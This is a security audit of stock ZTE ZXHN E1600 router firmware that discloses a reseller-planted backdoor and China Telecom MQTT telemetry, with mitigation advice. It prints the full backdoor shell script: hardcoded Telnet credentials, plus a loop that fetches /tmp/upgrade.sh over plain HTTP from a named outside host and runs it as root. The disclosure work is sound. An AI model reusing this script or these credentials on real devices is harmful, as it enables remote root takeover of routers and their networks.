# Stock Firmware Security Audit — `/etc/enable` HTTP RCE Backdoor & CTCC Telemetry

> [!CAUTION]
> **Critical Finding**: The stock CTCC `V1.0.1.0B1.1001` firmware shipped on this ZTE ZXHN E1600 unit (`backups/mtd5_slot0.bin` and `backups/mtd6_slot1.bin`) contains a **pre-installed unauthenticated plain-HTTP root RCE backdoor** (`/etc/enable`, launched on every boot by `/etc/init.norm`) alongside **China Telecom CTCC cloud MQTT telemetry** (`cspd` + `libmqtt.so`).
>
> **Never connect the router's `WAN` port to the internet while booted into the stock firmware slot (`slot0`), and never deploy the stock firmware on a trusted LAN.**

---

## 1. Live UART Observation

During cold boot of stock `slot0` with internet access attached, the UART console logged an unsolicited HTTP download of `/tmp/upgrade.sh` from a Chinese IP address (`121.40.145.22`, Alibaba Cloud), interleaved with CTCC MQTT ping-probe logs:

```text
Resolving php.long.ah.cn... 121.40.145.22
Connecting to php.long.ah.cn|121.40.145.22|:80... 11930:23:55 [OSS][Notice] [pc.c(1473)ProgramExit] process ping[1272](Mode:0x6) exiting
11930:23:55 [OSS][Notice] [pc.c(1511)ProgramExit] sendprogstop: ping[1272]  died,fatherPID[cspd.cspd.PingTracert_mgr] exit_code = 1 exit_status = 1
11930:23:55 [PingTracert_mgr][Info] [ping_mgr.c(1113)ProcStopMsg] Begin of Function :ptProcess->Pid = 1272,ptProcess->ExitCode=1
11930:23:55 [PingTracert_mgr][Info] [ping_mgr.c(1816)ParaPing] Begin of Function :ParaPing sFileName = /var/tmp/pingmqtt.01.MQTT_PID_0_ipv4.conf
11930:23:55 [PingTracert_mgr][Info] [ping_mgr.c(1223)DelPingLinkNode] Begin of Function :DelPingLinkNode
connected.
HTTP request sent, awaiting response... 200 OK
filecontlen=(133), tmpSize=(34370969)
Length: 133Length: 133 [text/html]
Saving to: '/tmp/upgrade.sh'
```

---

## 2. Binary-Verified Evidence in Flash Backups (`backups/`)

Read-only JFFS2 inspection of `backups/mtd5_slot0.bin` (plaintext JFFS2 rootfs starting at `+0x3a0000`) traced the exact origin of both behaviors:

### 2.1 Reseller / Grey-Market Backdoor (`/etc/enable`)

- **Trigger**: `/etc/init.norm` (JFFS2 inode `500`, `backups/mtd5_slot0.bin @ 0xc31c04`) spawns the backdoor asynchronously on every normal boot:
  ```sh
  sh /etc/enable&
  ```
- **Payload**: `/etc/enable` (JFFS2 inode `490`, `backups/mtd5_slot0.bin @ 0xc2fdd0`, `755` bytes, ZLIB-compressed JFFS2 node):
  ```sh
  sleep 20
  sendcmd 1 DB set TelnetCfg 0 TS_Enable 1
  sendcmd 1 DB set TelnetCfg 0 Lan_Enable 1
  sendcmd 1 DB set TelnetCfg 0 TS_UName visitor
  sendcmd 1 DB set TelnetCfg 0 TS_UPwd wang@df.75
  sendcmd 1 DB save
  sleep 5
  telnetd&

  rec_date=1727679200
  def_route=`busybox route | grep "192.168" | awk '{print $1}'`
  local_ip=`echo ${def_route%.*}.1`
  svr_ip=`echo ${def_route%.*}.79`

  while true
  do
      sleep 1
      cur_date=`date +%s`
      if [ $cur_date -le $rec_date ];then
         wget -T 2 http://$svr_ip/1600/1600.php -O /tmp/upgrade.sh
         if [ 0 -eq $? ];then
            break
         fi
      else
          wget -T 10 http://php.long.ah.cn/route/e1600.php -O /tmp/upgrade.sh
          if [ 0 -eq $? ];then
             break
          fi
      fi
  done
  sh /tmp/upgrade.sh
  ```

### Technical Risk Breakdown

| Mechanism | Behavior | Security Impact |
|---|---|---|
| **Hardcoded Telnet backdoor** | Enables Telnet on LAN (`TelnetCfg` `TS_Enable=1`, `Lan_Enable=1`), sets credentials `visitor` / `wang@df.75`, saves to flash DB, and runs `telnetd&`. | Any device on LAN can log into the router via Telnet with hardcoded reseller credentials. |
| **Pre-NTP local provisioning pull** | While `date +%s <= 1727679200` (`2024-09-30 07:33:20 UTC`), polls `http://<192.168.x>.79/1600/1600.php` every second, writes to `/tmp/upgrade.sh`, and executes `sh /tmp/upgrade.sh`. | Unauthenticated LAN root RCE if any host at `.79` serves HTTP port 80. |
| **Post-NTP internet RCE pull** | Once NTP advances past `2024-09-30`, polls `http://php.long.ah.cn/route/e1600.php` (`121.40.145.22`, Alibaba Cloud, China) over **plain HTTP** (no TLS, no signature check) and immediately executes `sh /tmp/upgrade.sh` as **`root`**. | **Complete remote root takeover** by whoever controls `php.long.ah.cn`, acquires the domain if it expires, or performs an on-path HTTP MITM attack. |

> [!NOTE]
> The hardcoded username/password (`wang@df.75`) and local `.79` provisioning subnet indicate this implant was almost certainly injected into the plaintext JFFS2 rootfs by a grey-market reseller to batch-unlock/provision secondhand China Telecom E1600 routers — not by ZTE itself. Regardless of original intent, it leaves a permanent plain-HTTP root RCE backdoor in the firmware.

---

### 2.2 Stock CTCC Cloud Telemetry (`cspd` / `libmqtt.so` / `ctcap`)

Separate from `/etc/enable`, the vendor China Telecom (`CTCC`) middleware baked into `mtd5_slot0.bin`, `mtd3_usercfg.bin`, and `mtd7_userdata.bin` (`ctcap`) includes active operator cloud telemetry:

- **`cspd` + `libmqtt.so`** (`backups/mtd5_slot0.bin @ 0x4f16c8..0x6e0ad4`): Manages persistent MQTT sessions (`mqttsrv_mgr.c`, `/etc/mqtt/comm_mqtt_config.json`, `mqtt.01.MQTT_PID`, `mqtt.02.HNMP_PID`, `mqtt.03.RPC_PID`) and HTTP bind/auth endpoints (`http_router_post_bind`, `http_router_get_userinfo_sync`).
- **`PingTracert_mgr`** (`backups/mtd3_usercfg.bin @ 0x40d24`, `0x41284`): Periodically invokes `ping` with `/var/tmp/pingmqtt.01.MQTT_PID_0_ipv4.conf` to test reachability to CTCC MQTT endpoints.
- **`ctcap` plugin subsystem** (`backups/mtd7_userdata.bin`, `0x06e00000..0x07a00000`): Contains `appd` (which downloads/installs `.ipk` plugins via `wget` to `/tmp/ap-plugin.ipk`) plus pre-installed `apmaintain.ipk`, `elinkclt.ipk`, `qlink.ipk`, and `testapp`.

---

## 3. Mitigation & Operational Guidance

1. **Run OpenWrt `25.12.6` (`slot1`) exclusively for production use**:
   - Our source-built OpenWrt `25.12.6` + Linux `6.18.55` image on `slot1` contains **zero** vendor binaries (`cspd`, `libmqtt.so`, `appd`, `ctcap`) and **zero** `/etc/enable` backdoor scripts.
2. **Keep `WAN` physically unplugged whenever booting stock `slot0`**:
   - If you temporarily switch to `slot0` (e.g. for fallback testing or Stock Web UI `factory.bin` validation), connect **only** a local LAN cable to your PC with no internet route so `/etc/enable` cannot reach `php.long.ah.cn` and `cspd` cannot reach CTCC MQTT servers.
3. **Optional future hardening**:
   - Once OpenWrt `sysupgrade` and recovery are fully proven to your satisfaction, you only ever need stock `slot0` as an offline emergency bootloader-level fallback (or it can be kept permanently offline with `WAN` unplugged if ever switched to).
